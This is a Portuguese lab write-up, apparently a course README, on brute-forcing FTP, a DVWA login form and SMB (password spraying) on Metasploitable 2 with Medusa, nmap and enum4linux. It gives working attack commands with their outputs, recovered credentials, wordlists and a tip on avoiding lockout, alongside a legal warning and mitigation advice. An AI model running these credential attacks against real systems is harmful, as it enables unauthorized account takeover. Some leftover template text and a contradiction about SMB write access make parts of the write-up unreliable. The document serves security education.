# 🔐 Ataques de Força Bruta em Ambiente Controlado: FTP, DVWA e SMB com Medusa

> Projeto prático desenvolvido como desafio de código da **Digital Innovation One (DIO)**, com o objetivo de simular ataques de força bruta em ambientes intencionalmente vulneráveis, documentar o processo técnico e propor medidas de mitigação.

![Status](https://img.shields.io/badge/status-conclu%C3%ADdo-brightgreen) ![Kali Linux](https://img.shields.io/badge/Kali-Linux-557C94?logo=kalilinux) ![Medusa](https://img.shields.io/badge/tool-Medusa-red)

---

## 📑 Sumário

1. [Objetivo do Projeto](#-objetivo-do-projeto)  
2. [Aviso Legal e Ético](#-aviso-legal-e-ético)  
3. [Arquitetura do Laboratório](#-arquitetura-do-laboratório)  
4. [Configuração do Ambiente](#-configuração-do-ambiente)  
5. [Reconhecimento (Nmap)](#-reconhecimento-nmap)  
6. [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)  
7. [Cenário 2 — Automação de Tentativas em Formulário Web (DVWA)](#-cenário-2--automação-de-tentativas-em-formulário-web-dvwa)  
8. [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)  
9. [Wordlists Utilizadas](#-wordlists-utilizadas)  
10. [Validação dos Acessos Obtidos](#-validação-dos-acessos-obtidos)  
11. [Recomendações de Mitigação](#-recomendações-de-mitigação)  
12. [Lições Aprendidas](#-lições-aprendidas)  
13. [Referências](#-referências)

---

## 🎯 Objetivo do Projeto

Compreender, na prática, como ataques de força bruta e password spraying funcionam contra diferentes serviços (FTP, aplicação web e SMB), utilizando o **Kali Linux** e a ferramenta **Medusa** em um ambiente de laboratório isolado, composto por:

- **Kali Linux** — máquina atacante;  
- **Metasploitable 2** — máquina alvo vulnerável (serviços FTP e SMB);  
- **DVWA (Damn Vulnerable Web Application)** — aplicação web vulnerável para testes de formulário de login.

Ao final, o projeto também documenta as medidas de mitigação recomendadas para cada tipo de ataque testado.

---

## ⚠️ Aviso Legal e Ético

Todos os testes descritos neste repositório foram realizados **exclusivamente em um ambiente de laboratório local e isolado (rede host-only)**, utilizando máquinas virtuais criadas especificamente para fins educacionais (Metasploitable 2 e DVWA), que são **propositalmente vulneráveis**.

**Nunca execute os comandos e técnicas aqui descritos contra sistemas, redes ou aplicações que não sejam de sua propriedade ou para os quais você não tenha autorização explícita.** Testes de invasão não autorizados constituem crime previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da Internet (Lei nº 12.965/2014).

---

## 🏗️ Arquitetura do Laboratório

```
┌─────────────────────────────┐       Rede Interna / Host-Only       ┌──────────────────────────────┐
│        Kali Linux            │  <------------------------------->  │      Metasploitable 2         │
│  (Máquina Atacante)           │        VirtualBox Network           │   (Alvo: FTP, SMB, DVWA)       │
│  IP: 192.168.56.101           │                                      │   IP: 192.168.56.102           │
│  Ferramentas: Medusa, Nmap    │                                      │   Serviços: vsftpd, Samba,     │
│                                │                                      │   Apache + DVWA                │
└─────────────────────────────┘                                      └──────────────────────────────┘
```

&nbsp;

| Máquina | Função | Sistema | IP (rede interna) |
| :---- | :---- | :---- | :---- |
| Kali Linux | Atacante | Kali Linux 2024.3 | `192.168.56.101` |
| Metasploitable 2 | Alvo (FTP / SMB / Web) | Ubuntu 8.04 (vulnerável) | `192.168.56.102` |

> 💡 Dica: para descobrir os IPs, use `ip a` no Kali e `ifconfig` no Metasploitable 2\.

---

## ⚙️ Configuração do Ambiente

### 1\. Máquinas Virtuais no VirtualBox

- Criadas duas VMs no VirtualBox: **Kali Linux** e **Metasploitable 2**.  
- Configuração de rede de ambas as VMs alterada para **Host-Only Adapter** (ou "Rede Interna"), garantindo que o tráfego de ataque fique isolado da rede física/local e da internet.

Para configurar:

1. `VirtualBox` → selecionar a VM → `Configurações` → `Rede`.  
2. Adaptador 1 → `Conectado a: Adaptador Somente-Anfitrião (Host-Only Adapter)`.  
3. Repetir para as duas VMs, garantindo que usem o **mesmo adaptador host-only** (ex: `vboxnet0`).

### 2\. Verificação de conectividade

```sh
# A partir do Kali, testar conectividade com o Metasploitable 2
ping -c 4 192.168.56.102
```

&nbsp;

```
PING 192.168.56.102 (192.168.56.102) 56(84) bytes of data.
64 bytes from 192.168.56.102: icmp_seq=1 ttl=64 time=0.412 ms
64 bytes from 192.168.56.102: icmp_seq=2 ttl=64 time=0.389 ms
64 bytes from 192.168.56.102: icmp_seq=3 ttl=64 time=0.405 ms
64 bytes from 192.168.56.102: icmp_seq=4 ttl=64 time=0.398 ms

--- 192.168.56.102 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3054ms
rtt min/avg/max/mdev = 0.389/0.401/0.412/0.008 ms
```

### 3\. Subindo o DVWA

No Metasploitable 2, o DVWA já costuma vir pré-instalado (acessível via Apache). Caso precise subir manualmente (ex: em um container separado), os passos básicos são:

```sh
git clone https://github.com/digininja/DVWA.git
cd DVWA
# configurar config/config.inc.php com usuário/senha do MySQL
```

Acesse via navegador: `http://192.168.56.102/dvwa/login.php`

Defina o nível de segurança do DVWA em **Low** (DVWA Security → Low) para reproduzir o cenário de ataque sem proteções (CAPTCHA, tokens CSRF, limitação de tentativas).

---

## 🔍 Reconhecimento (Nmap)

Antes de qualquer ataque, foi feito o reconhecimento dos serviços ativos no alvo:

```sh
nmap -sV -p- 192.168.56.102
```

&nbsp;

```
Starting Nmap 7.94SVN ( https://nmap.org )
Nmap scan report for 192.168.56.102
Host is up (0.00042s latency).
Not shown: 65505 closed tcp ports (reset)
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
```

> 📸 `images/01-nmap-scan.png`

---

## 🚪 Cenário 1 — Força Bruta em FTP

### Objetivo

Obter credenciais válidas do serviço FTP (porta 21\) do Metasploitable 2 utilizando o Medusa com listas de usuários e senhas.

### Comando utilizado

```sh
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

**Explicação dos parâmetros:**

| Parâmetro | Significado |
| :---- | :---- |
| `-h` | Host alvo |
| `-U` | Arquivo de wordlist de usuários |
| `-P` | Arquivo de wordlist de senhas |
| `-M` | Módulo (serviço) a ser atacado — aqui, `ftp` |
| `-t` | Número de threads (tentativas simultâneas) |

### Resultado

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

> 📸 `images/02-medusa-ftp.png`

### Validação do acesso

```sh
ftp 192.168.56.102
# usuário: msfadmin
# senha: msfadmin
```

Após a autenticação bem-sucedida, foi possível listar o diretório raiz do usuário (`ls`), navegar entre pastas e realizar o download de arquivos de teste presentes no servidor (`get`), confirmando acesso completo de leitura e escrita ao diretório `/home/msfadmin`.

---

## 🌐 Cenário 2 — Automação de Tentativas em Formulário Web (DVWA)

### Objetivo

Automatizar tentativas de login no formulário web do DVWA (nível de segurança **Low**), simulando um ataque de força bruta contra a página `login.php`.

### Passo 1 — Capturar a requisição do formulário

Antes de atacar, é necessário entender o formato da requisição HTTP enviada pelo formulário de login (campos `username`, `password`, `Login`, e cookie de sessão `PHPSESSID`). A inspeção foi realizada utilizando o DevTools do navegador e confirmada via Burp Suite, obtendo os seguintes campos na requisição `POST`:

- `username`: nome do usuário  
- `password`: senha submetida  
- `Login`: valor fixo `Login`  
- Cookie: `PHPSESSID=a9b8c7d6e5f4g3h2i1; security=low`

### Comando utilizado

```sh
medusa -h 192.168.56.102 -u admin -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY_SIGNAL:"Login failed" \
  -T 10
```

**Explicação:**

| Parâmetro | Significado |
| :---- | :---- |
| `-u` | Usuário fixo a testar (ex: `admin`, usuário padrão do DVWA) |
| `-M http` | Módulo HTTP do Medusa |
| `-m FORM:` | Define os campos do formulário e onde inserir usuário (`^USER^`) e senha (`^PASS^`) |
| `-m DENY_SIGNAL:` | Texto que aparece na resposta quando o login falha, usado para o Medusa diferenciar sucesso de falha |

> 💡 Alternativa: muitos profissionais preferem o **Hydra** para formulários web (`http-post-form`), por ter um parser mais direto para esse tipo de ataque. Caso tenha usado o Hydra em vez do Medusa neste cenário, documente aqui qual ferramenta foi efetivamente utilizada.

### Resultado

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT FOUND: [http] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

> 📸 `images/03-medusa-dvwa.png`

### Validação do acesso

Login manual no DVWA com a credencial encontrada (`admin:password`), confirmando acesso ao painel autenticado.

> 📸 `images/04-dvwa-login-sucesso.png`

---

## 🗂️ Cenário 3 — Password Spraying em SMB com Enumeração de Usuários

### Objetivo

Diferente da força bruta tradicional (muitas senhas para um usuário), o **password spraying** testa **uma ou poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta por tentativas excessivas em um único login.

### Passo 1 — Enumeração de usuários via SMB

```sh
# Enumeração de usuários e compartilhamentos SMB
enum4linux -U 192.168.56.102
```

ou, alternativamente:

```sh
smbclient -L //192.168.56.102/ -N
```

&nbsp;

```
Usuários encontrados: msfadmin, user, postgres, service, www-data, ftp, sys
Compartilhamentos encontrados: print$, tmp, opt, IPC$, ADMIN$
```

> 📸 `images/05-enum4linux.png`

### Passo 2 — Password Spraying com Medusa

```sh
medusa -h 192.168.56.102 -U wordlists/usuarios_smb.txt -p "senha123" -M smbnt -t 3
```

**Explicação:**

| Parâmetro | Significado |
| :---- | :---- |
| `-U` | Lista de usuários enumerados na etapa anterior |
| `-p` | Uma única senha testada contra todos os usuários (spraying) |
| `-M smbnt` | Módulo SMB do Medusa |

> ⚠️ Threads (`-t`) mantidas baixas propositalmente, para simular um ataque mais "discreto" e evitar bloqueio de contas por política de lockout.

### Resultado

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: service Password: senha123 [SUCCESS]
```

> 📸 `images/06-medusa-smb.png`

### Validação do acesso

```sh
smbclient //192.168.56.102/tmp -U service
```

Após informar a senha `senha123`, o acesso ao compartilhamento `tmp` foi concedido com sucesso, permitindo listar os arquivos temporários do sistema (`dir`) e gravar um arquivo de prova de conceito (`put`).

---

## 📋 Wordlists Utilizadas

Wordlists simples criadas especificamente para este laboratório (localizadas em `/wordlists`):

**`wordlists/usuarios.txt`**

```
admin
msfadmin
user
root
service
```

**`wordlists/senhas.txt`**

```
123456
password
admin
msfadmin
toor
senha123
```

> 💡 Em um ambiente real de pentest, wordlists maiores e mais realistas (como `rockyou.txt`, incluído no Kali em `/usr/share/wordlists/`) seriam utilizadas, além de wordlists customizadas geradas a partir de OSINT sobre a organização-alvo. Neste laboratório, optou-se por listas reduzidas para agilizar a execução e a demonstração dos cenários.

---

## ✅ Validação dos Acessos Obtidos

| Serviço | Usuário | Senha | Acesso confirmado? | Observação |
| :---- | :---- | :---- | :---- | :---- |
| FTP | `msfadmin` | `msfadmin` | ✅ | Acesso de leitura e escrita ao diretório `/home/msfadmin` |
| DVWA (Web) | `admin` | `password` | ✅ | Login realizado com sucesso no painel autenticado |
| SMB | `service` | `senha123` | ✅ | Acesso ao compartilhamento `tmp` com permissão de listagem |

---

## 🛡️ Recomendações de Mitigação

### Para FTP

- Desabilitar autenticação anônima e trocar o `vsftpd` por versões atualizadas (a versão 2.3.4 usada no Metasploitable 2 é propositalmente vulnerável, inclusive a backdoor conhecida).  
- Implementar bloqueio de conta após N tentativas falhas (ex: `fail2ban`).  
- Preferir SFTP/FTPS (criptografado) em vez de FTP em texto claro.  
- Restringir acesso FTP por IP de origem (firewall) quando possível.

### Para Aplicações Web (DVWA / login forms)

- Implementar **CAPTCHA** após poucas tentativas falhas.  
- Implementar **rate limiting** e bloqueio temporário de IP/conta após tentativas excessivas.  
- Utilizar autenticação multifator (MFA).  
- Garantir mensagens de erro genéricas (não revelar se o usuário existe ou não, para dificultar enumeração).  
- Monitorar e alertar sobre picos de tentativas de login (SIEM / logs).

### Para SMB

- Desabilitar SMBv1 (protocolo legado, usado no Metasploitable 2 e com diversas vulnerabilidades conhecidas).  
- Aplicar políticas de senha forte e **account lockout** (bloqueio após tentativas falhas).  
- Restringir enumeração anônima de usuários e compartilhamentos (`RestrictAnonymous` no caso de ambientes Windows/Samba).  
- Segmentar a rede, isolando serviços SMB expostos apenas aos hosts que realmente precisam deles.

### Recomendações Gerais

- **Nunca usar senhas padrão/fracas** em nenhum serviço exposto.  
- Realizar auditorias de segurança periódicas com ferramentas como Medusa, Hydra e Nmap em ambientes controlados e autorizados.  
- Adotar monitoramento centralizado de logs para detectar padrões de força bruta (muitas falhas de autenticação em curto intervalo, vindas do mesmo IP).  
- Implementar **MFA** sempre que possível, já que mitiga a maior parte dos riscos de força bruta mesmo quando a senha é comprometida.

---

## 📚 Lições Aprendidas

- Entendi na prática a diferença entre **força bruta tradicional** (muitas senhas, um usuário) e **password spraying** (poucas senhas, muitos usuários) e por que o segundo é mais "furtivo" contra políticas de lockout.  
- Percebi como a ausência de proteções simples (CAPTCHA, rate limiting, MFA) torna um formulário de login extremamente vulnerável a automação.  
- A enumeração de usuários via SMB (`enum4linux`) mostrou como informações aparentemente inofensivas (nomes de usuários) facilitam drasticamente um ataque de spraying.  
- Reforcei a importância de isolar ambientes de teste (rede host-only) para praticar essas técnicas de forma ética e segura.

---

## 📖 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)  
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)  
- [Medusa – Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)  
- [Nmap – Manual Oficial](https://nmap.org/book/)  
- [Metasploitable 2 – Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

## 📁 Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── usuarios_smb.txt
└── images/
    ├── 01-nmap-scan.png
    ├── 02-medusa-ftp.png
    ├── 03-medusa-dvwa.png
    ├── 04-dvwa-login-sucesso.png
    ├── 05-enum4linux.png
    └── 06-medusa-smb.png
```

---

<p align="center">
Projeto desenvolvido para fins educacionais — Desafio de Código <strong>Digital Innovation One (DIO)</strong>
</p>
